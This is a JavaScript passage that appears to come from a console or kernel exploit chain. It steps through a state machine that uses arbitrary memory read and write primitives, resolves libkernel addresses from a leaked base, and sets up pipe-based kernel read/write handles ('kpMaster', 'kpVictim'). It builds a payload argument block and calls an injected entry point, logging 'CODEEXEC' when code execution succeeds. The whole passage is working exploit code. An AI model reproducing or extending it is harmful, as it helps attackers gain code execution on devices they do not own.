        const s4 = rv('rbS4'), w2 = rv('rbW2'), s5 = rv('rbS5'), r2 = rv('rbR2');
        let bssEnd = 0n; try { const rb2 = read_buffer(q.sPage + 0x20, 8); bssEnd = p756U64(rb2, 0); } catch (e) {}
        q.bssEndOk = (s4 === 0 && w2 === 8 && s5 === 0 && r2 === 8 && bssEnd === BigInt.asUintN(64, BigInt(q.jxRxAddr) + 0x5c960n));
        let v0 = 0n, v1 = 0n, v2 = 0n, v3 = 0n, rb = null;
        try { rb = read_buffer(q.sPage, 0x20); } catch (e) {}
        if (rb && rb.length >= 0x20) { v0 = p756U64(rb, 0); v1 = p756U64(rb, 8); v2 = p756U64(rb, 0x10); v3 = p756U64(rb, 0x18); }
        q.jxImageOk = (s0 === 0 && w0 === 0x10 && s1 === 0x10 && w1 === 0x10 && s2 === 0 && rr === 0x20 && v0 === q.rbExp0 && v1 === q.rbExp1 && v2 === q.rbExp2 && v3 === q.rbExp3);
        if (q.jxImageOk) {
          q.stubAddr = q.jxRxAddr + 0x5f000;
          q.jxStep = 'stub';
        } else toVerify();
        p756Sync('P756JX', `step=rbcheck|io=${s0},${w0},${s1},${w1},${s2},${rr}|s3=${s3}|rxWr=${rxWr}|bssEnd=0x${bssEnd.toString(16)}|bssEndOk=${q.bssEndOk ? 1 : 0}|v0=0x${v0.toString(16)}|e0=0x${q.rbExp0.toString(16)}|v1=0x${v1.toString(16)}|e1=0x${q.rbExp1.toString(16)}|v2=0x${v2.toString(16)}|e2=0x${q.rbExp2.toString(16)}|v3=0x${v3.toString(16)}|e3=0x${q.rbExp3.toString(16)}|imageOk=${q.jxImageOk ? 1 : 0}|next=${q.jxStep}|phase=${q.phase}|err=${err}`);
        return false;
      }
      if (q.jxStep === 'stub') {
        const raw = v[q.ridx['stubCall']];
        const raw64 = (raw === null || raw === undefined) ? 0n : BigInt.asUintN(64, raw);
        const eax = rv('stubCall');
        q.stubRet = raw64; q.stubEax = eax;
        q.stubOk = (raw64 === 0x41414141n || eax === 0x41414141);
        if (q.stubOk) {
          write_buffer(q.sPage, new Uint8Array(0x300));
          const getpidPtr = BigInt.asUintN(64, BigInt(q.resKBase) + 0x1ba50n);
          write64(q.sPage + 0x00, getpidPtr);
          write64(q.sPage + 0x08, BigInt.asUintN(64, BigInt(q.sPage + 0x100)));
          write64(q.sPage + 0x10, BigInt.asUintN(64, BigInt(q.sPage + 0x120)));
          write64(q.sPage + 0x18, q.kpPipeFile);
          write64(q.sPage + 0x20, q.kpKdata);
          write64(q.sPage + 0x28, BigInt.asUintN(64, BigInt(q.sPage + 0x140)));
          write32(q.sPage + 0x100, q.kpPipe0 >>> 0); write32(q.sPage + 0x104, q.kpPipe1 >>> 0);
          write32(q.sPage + 0x120, q.kpMaster >>> 0); write32(q.sPage + 0x124, q.kpVictim >>> 0);
          write32(q.sPage + 0x140, 0);
          q.entryArg = q.sPage;
          q.jxStep = 'call';
        } else toVerify();
        p756Sync('P756JX', `step=stub|eax=0x${(eax >>> 0).toString(16)}|ret=0x${raw64.toString(16)}|stubOk=${q.stubOk ? 1 : 0}|rxWr=${q.rxWr}|imageOk=${q.jxImageOk ? 1 : 0}|kpM=${q.kpMaster}|kpV=${q.kpVictim}|kpP=${q.kpPipe0},${q.kpPipe1}|kpipe=0x${q.kpPipeFile.toString(16)}|kdata=0x${q.kpKdata.toString(16)}|next=${q.jxStep}|phase=${q.phase}|err=${err}`);
        return false;
      }
      if (q.jxStep === 'dlcall') {
        const raw = v[q.ridx['dlCall']];
        const raw64 = (raw === null || raw === undefined) ? 0n : BigInt.asUintN(64, raw);
        const eax = rv('dlCall');
        let outP = 0n;
        try { const b = read_memory(q.sPage + 0x148, 8, 'P756DLOUT'); outP = p756U64(b, 0); } catch (e) {}
        q.dlRaw = raw64; q.dlRet = eax; q.dlOut = outP;
        const libkHint = BigInt.asUintN(64, BigInt(q.resKBase) + 0x10b50n);
        q.dlOk = (eax === 0 && outP === libkHint);
        {
          // Pass real libkernel sceKernelDlsym as payload_args->sys_dynlib_dlsym; entry resolves its syscall thunk itself.
          const dlsymPtr = BigInt.asUintN(64, BigInt(q.resKBase) + 0x10b50n);
          write_buffer(q.sPage, new Uint8Array(0x200));
          write64(q.sPage + 0x00, dlsymPtr);
          write64(q.sPage + 0x08, q.sPage + 0x100);
          write64(q.sPage + 0x10, q.sPage + 0x120);
          write64(q.sPage + 0x18, 0);
          write64(q.sPage + 0x20, 0);
          write64(q.sPage + 0x28, q.sPage + 0x140);
          write32(q.sPage + 0x100, 0); write32(q.sPage + 0x104, 0);
          write32(q.sPage + 0x120, 0); write32(q.sPage + 0x124, 0);
          write32(q.sPage + 0x140, 0);
          q.entryArg = q.sPage;
          q.jxStep = 'call';
        }
        p756Sync('P756JX', `step=dlcall|eax=0x${(eax >>> 0).toString(16)}|raw=0x${raw64.toString(16)}|out=0x${outP.toString(16)}|hint=0x${libkHint.toString(16)}|dlOk=${q.dlOk ? 1 : 0}|next=${q.jxStep}|phase=${q.phase}|err=${err}`);
        return false;
      }
      if (q.jxStep === 'call') {
        const raw = v[q.ridx['jxCall']];
        const raw64 = (raw === null || raw === undefined) ? 0n : BigInt.asUintN(64, raw);
        const eax = rv('jxCall');
        q.jxEax = eax; q.jxRet = raw64; q.jxEntryCalled = true;
        let outU = 0;
        try { const b = read_memory(q.sPage + 0x140, 4, 'P756OUT'); outU = p756U32(b, 0) >>> 0; } catch (e) {}
        const outS = outU > 0x7fffffff ? outU - 0x100000000 : outU;
        q.entryOut = outS;
        q.jxEntryOk = (outU === 0);
        q.jxOk = q.jxImageOk && q.jxEntryOk;
        toVerify();
        p756Sync('P756JX', `step=entry|eax=0x${(eax >>> 0).toString(16)}|ret=0x${raw64.toString(16)}|outRaw=0x${outU.toString(16)}|out=${outS}|entryOk=${q.jxEntryOk ? 1 : 0}|imageOk=${q.jxImageOk ? 1 : 0}|CODEEXEC=${q.jxOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
        return false;
      }
      toVerify();
      p756Sync('P756JX', `step=unknown:${q.jxStep}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'cleanup') {
      if (q.cleanupN > 0) q.cleanupCur = q.cleanupStartUsed + q.cleanupN;
      if (q.cleanupInitQueued) q.cleanupInitDone = true;
      const err = p756ReadErrno(v, q);
      const remaining = q.closeEnabled && q.cleanupCur <= q.cleanupEnd;
      if (q.cleanupInitDone && !remaining) {
        if (!q.finalEmitted) { q.finalEmitted = true; p756EmitFinal(q, err); }
        return true;
      }
      if (R === P756_ROUNDS - 1) {
        if (!q.finalEmitted) { q.finalEmitted = true; p756EmitFinal(q, err); }
        return true;
      }
      return false;
    }
    return false;
  }
  return false;
}
